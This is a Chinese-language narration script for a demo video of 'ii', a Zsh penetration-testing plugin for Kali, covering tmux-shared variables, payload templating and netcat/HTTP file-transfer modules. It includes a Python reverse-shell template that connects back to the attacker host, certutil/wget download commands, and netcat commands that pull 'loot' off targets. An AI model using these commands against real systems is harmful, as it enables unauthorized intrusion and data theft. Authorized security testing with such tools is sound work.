# ii — 介紹腳本（demo / transcript）

> 用途：錄製影片時逐段念出的講稿。每段開頭有 `[畫面]` 提示，念速中等約 8～10 分鐘。
> 版本：v0.2.14（commit `ca27ab7`）。

---

## [畫面] ii-icon + 標題頁

大家好，今天介紹一個滲透測試用的 Zsh 外掛——**ii**。

ii 的定位很明確：讓你在 Kali 上快速、可靠地操作目標機器。
它的設計哲學只有三句話——

第一，共享狀態放在目前 tmux session 的 `ii_` 環境變數裡，沒有 daemon、沒有狀態檔。
第二，Zsh 擁有所有公開指令與渲染邏輯；Go 只在 opt-in 的 combo 工作流中啟動一個 process，用完就結束。
第三，載入式模組（module）讓功能可以獨立成長，不需要動核心程式碼。

接下來我們從變數、payload、combo，一路走到最新的 module 系統來看實際用法。

---

## [畫面] doc/demo/variables.html

先講變數共享。

ii 把 `lhost`、`rhost`、`lport` 這些常見參數存在 tmux session scope 的環境變數裡。
設定很直觀：

```
ii s lhost 192.0.2.10
ii s rhost 203.0.113.50
```

`lhost` 設完之後，ii 會自動偵測 `rhost`——如果本機有 tun0、eth0 等介面，ii 會根據 lhost 的網段推薦合理的遠端 IP。

取得變數可以用 `ii g lhost`，它同時把值複製到剪貼簿；也可以一次列出所有 ii_ 變數：

```
ii ls
ii l          ← 短命令，一樣列出
```

如果想匯出成 dotenv 格式讓其他工具讀取，直接：

```
ii export -f .env
```

最後，`ii load .env` 可以把檔案裡的鍵值對全部寫回 tmux session。變數的生命週期就是一個 session，關掉重新開機不會殘留，也不會跟別的工作區打架。

---

## [畫面] doc/demo/payloads.html

接下來是 payload——這是 ii 最有辨識度的功能之一。

ii 內建了一套模板渲染引擎，支援兩種 token 語法：`%name%` 和 `${name}`。
你在終端機裡執行 `ii p`（ordinary payload），會看到一個互動式選單：

- 目錄結構是 `payloads/` 底下分 `combo / probe / script / shell` 等 namespace。
- 每個檔案是一組模板，內容長這樣：

```
# Lhost: %lhost%
# Lport: %lport%

import socket,subprocess,os;
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
s.connect(("%lhost%",int(%lport%)));
os.dup2(s.fileno(),0)
```

選完檔案之後，ii 會把 `%lhost%`、`%lport%` 替換成你剛才 `ii s lhost/rhost` 設的值，然後顯示渲染後的完整結果。你可以先檢查一下內容對不對，確認沒問題再按 Enter 執行——或者選擇複製到剪貼簿、寫入 `/www` 目錄。

如果你不想從檔案選，也可以直接貼上自訂的 payload：

```
ii pc          ← paste-and-copy，貼完直接複製
ii pe          ← paste-and-execute，貼完直接執行
```

整個流程是 Zsh 主導的；只有在 opt-in 的 `# flow: 1` combo 工作流中，ii 才會啟動一個 Go process 來處理多步驟的编排。平常使用完全不會碰 Go。

---

## [畫面] doc/demo/workflows.html

說到 combo 工作流，這是 ii 裡比較進階的部分。

Combo 允許你把多個 payload 串成一段流程——例如先上傳 netcat，再下達 reverse shell 指令。每個 stage 可以包含渲染、複製、執行的順序，Go helper 負責按順序執行並回報結果。

但要注意：combo 是 opt-in 的。一般的 `ii p`、`ii pc`、`ii pe` 不需要 Go；只有標記了 workflow 語法的 payload 才會觸發 combo 流程。而且每次只啟動一個 ii-go process，跑完就結束——沒有 daemon，沒有背景服務。

---

## [畫面] doc/demo/clipboard.html / tmux-integration.html

ii 的剪貼簿橋接也很完整。

一般複製走 `xclip`、`wl-copy`、`pbcopy`——ii 會自動偵測你目前的 display server（X11、Wayland、macOS）並選用對應的指令。
如果 `auto` 模式無法取得剪貼簿，你可以用 `ii g --backend xsel` 強制指定。

tmux 整合方面，ii 提供了一個原生的 popup——按下特定 hotkey 會跳出 tmux pane 內的小視窗，讓你直接搜尋變數或 payload，選完自動填入。這跟過去用 alias 替換 PROMPT、改 title 的做法完全不同：ii 不擁有 prompt 也不碰 shell 提示字元，它只在需要時彈出一個原生 tmux popup，干預極小。

---

## [畫面] doc/demo/modules.html（開頭）

好，重點來了——module 系統。

從 v0.2.12 開始，ii 引入了載入式模組。一個 module 就是 `II_MODULE_DIR` 下一個 `.zsh` 檔案，遵循簡單的合約：
- 檔名小寫連字號，例如 `fhttp.zsh`
- 第一行註記 `# ii-module: name`
- 實作 `ii_module_name_run()` function

公開介面只有三個指令：

```
ii m          ← module help
ii ml         ← list modules
ii m fhttp upload --os lin --shell bash ...   ← 叫用特定模組
```

module 是 lazy load 的——第一次呼叫時才 source，之後在 calling shell 裡執行。變數、cwd、function 的改動都會保留，跟 ordinary payload 的 ownership model 一樣。外部二進位（像是 python3、nc）是在執行時檢查，不是在載入時。

目前有兩個內建 module：
- `fhttp` — HTTP 檔案傳輸，upload / download 雙向
- `fnc` — netcat 檔案傳輸，同樣支援 upload / download

---

## [畫面] doc/demo/modules.html（fhttp 段落）

先講 fhttp。

**Upload：Kali 給目標。**
你在 Kali 上指定一個本地檔案、port、target shell——module 會啟動 python3 http.server，然後印出 target 端應該執行的下載指令。

```
ii m fhttp upload --os lin --shell bash \
  --lfile /tmp/peas.txt --lport 9090
```

`--os win|lin` 選定 payload set 的 OS 段（互動省略時會問）；`--shell` 是對 `os/shell/method` 路徑 label 的 fuzz keyword，空 = 該 os 全部方法。shell segment 有三種：`cmd`、`powershell`、`bash`。每種印出的指令不同——cmd 給 certutil、bitsadmin、iwr；powershell 給 Invoke-WebRequest 和 curl.exe；bash 給 wget 和 curl。

**Download：目標回傳檔案。**
Kali 端跑 uploadserver，target 把檔案推回來，landing dir 預設是 `$PWD/ii-loot`。

```
ii m fhttp download --os win --shell cmd \
  --rfile '%TEMP%\x.exe' --lport 9090
```

---

## [畫面] --pic flag（用 cat 或 terminal 實機跑）

這裡有個很實用的旗標——`--pic`。

過去每次執行 module，它會把整個 shell 的指令全部印出來。但很多時候你只需要其中一個：例如 upload 有五種方法，但你確定目標端只有 certutil 能用，不想看其他四行。

不加 `--pic` 時走 pick-path flow：互動 shell 會問 `pick a path? [Enter=all / KW=fuzz / y=pick]: `——Enter 印全部、KW fuzz（單命中直接複製）、y 開 fzf command-select（Enter 印 / y 複製 / i 編輯後複製）；非互動 shell 直接印全部。

加上 `--pic` 之後，module 不會印整組指令了——它會直接從 catalog 裡挑出你要的那一行，複製到剪貼簿，然後照常啟動 Kali 端的 server。

```
ii m fhttp upload --os win --shell cmd \
  --lfile /tmp/nc64.exe --pic certutil
→ rendered file=%TEMP%\nc64.exe url=http://192.0.2.10:85/nc64.exe
→ copied win/cmd/certutil to clipboard
```

複製時會先印 `rendered k=v ...` 回報實際替換的 template 變數（key 排序），再確認 `copied <label> to clipboard`。如果你給 keyword，它會做 case-insensitive 過濾：單命中就直出，多選開 fzf；找不到就回 status 2。完全不給 keyword 的話，所有方法都會送進 fzf 讓你挑。

最後是兩個最常被省略的參數——`--lport` 和 `--lfile`。沒給 `--lport` 時 module 會 probe **81–91**、綁上第一個 free port；沒給 `--lfile` 時會先問你 `lfile path [Enter=dir picker]> `——直接輸入路徑就用它，按 Enter 則開啟一個 nnn-like 的目錄選單（fzf 做的、無新依賴：資料夾排前面、可以 descend/用 `../` 往上層、Esc abort）。順序是**先決定 port、再問檔案**，所以裸跑 `ii m fhttp upload` 也會一路被帶著走完 os/shell/pick-path 流程。

---

## [畫面] doc/demo/modules.html（fnc 段落）

接下來是 fnc——用 netcat 做檔案傳輸，適合 HTTP 被擋或太吵的環境。

**Upload：Kali listen、target 撥入。**
預設模式叫 kl（Kali-listens-target-connects）。你需要先設定 `lhost`，module 會 probe 常用 port（443, 1234, 4444, 8000…），第一個可用的就綁。

```
ii m fnc upload --os lin --shell bash \
  --lfile /tmp/nc64.exe --rdir /tmp
```

每個 shell segment 有不同的 method catalog：cmd 有 nc、powershell-nc；powershell 有 nc、powercat；bash 有 nc、dev-tcp、busybox。`--nc-path`（target 端的 nc）選填，win 預設 `nc.exe`、lin 預設 `nc`。

**Download：target 撥出檔案到 Kali。**

```
ii m fnc download --os win --shell cmd \
  --rfile '%TEMP%\report.exe'
```

landing dir 預設 `$PWD/ii-loot`，如果檔名重複會自動加 `(1)`、`(2)` 後綴——跟 uploadserver 的行為一致。

---

## [畫面] fnc --connect（實機或 terminal 截圖）

fnc 還有一個很酷的旗標：**`--connect`**。

預設是 Kali listen，但有時 target 能連出去、Kali 的 port 全被擋了。這時候 `--connect` 會翻轉方向——變成 tl（target-listens-Kali-connects）：

- target 端變成 listen form：`nc -l -p PORT > file`
- Kali 端反而去 dial target 的 rhost，並用 retry loop 重試直到 listener 接受
- port 是 `--lport` 或預設 443，不用做 local bind test

```
rhost=203.0.113.50
ii m fnc upload --os win \
  --lfile /tmp/nc64.exe --connect
→ busybox nc.exe -l -p 443 > %TEMP%\nc64.exe
→ nc.exe -l -p 443 > %TEMP%\nc64.exe
→ connecting to 203.0.113.50:443 (waiting for target listener; Ctrl-C to abort)...
```

`--pic` 和 `--connect` 可以疊加：catalog 會根據 mode 先建好，再挑。

---

## [畫面] 回到 index.html / 結尾

總結一下 ii 的核心價值——

第一，**零 daemon、零狀態檔**。所有共享狀態在 tmux session scope 裡，關掉就消失，不跟其他工作區衝突。
第二，**Zsh owns everything**。公開指令、payload 渲染、popup helper 都是 Zsh；Go 只在 combo workflow 中啟動一個 process。
第三，**module system 讓功能可以獨立成長**。fhttp、fnc 就是範例——它們是獨立的 `.zsh` 檔案，遵循簡單的合約，不需要動核心程式碼就能加入新的傳輸方式。

如果你正在找一個乾淨、可組合的滲透測試 shell tool，ii 值得試試看。
原始碼在 github.com/curtyuan/equipment-ii，歡迎 star 跟提 issue。感謝收看！
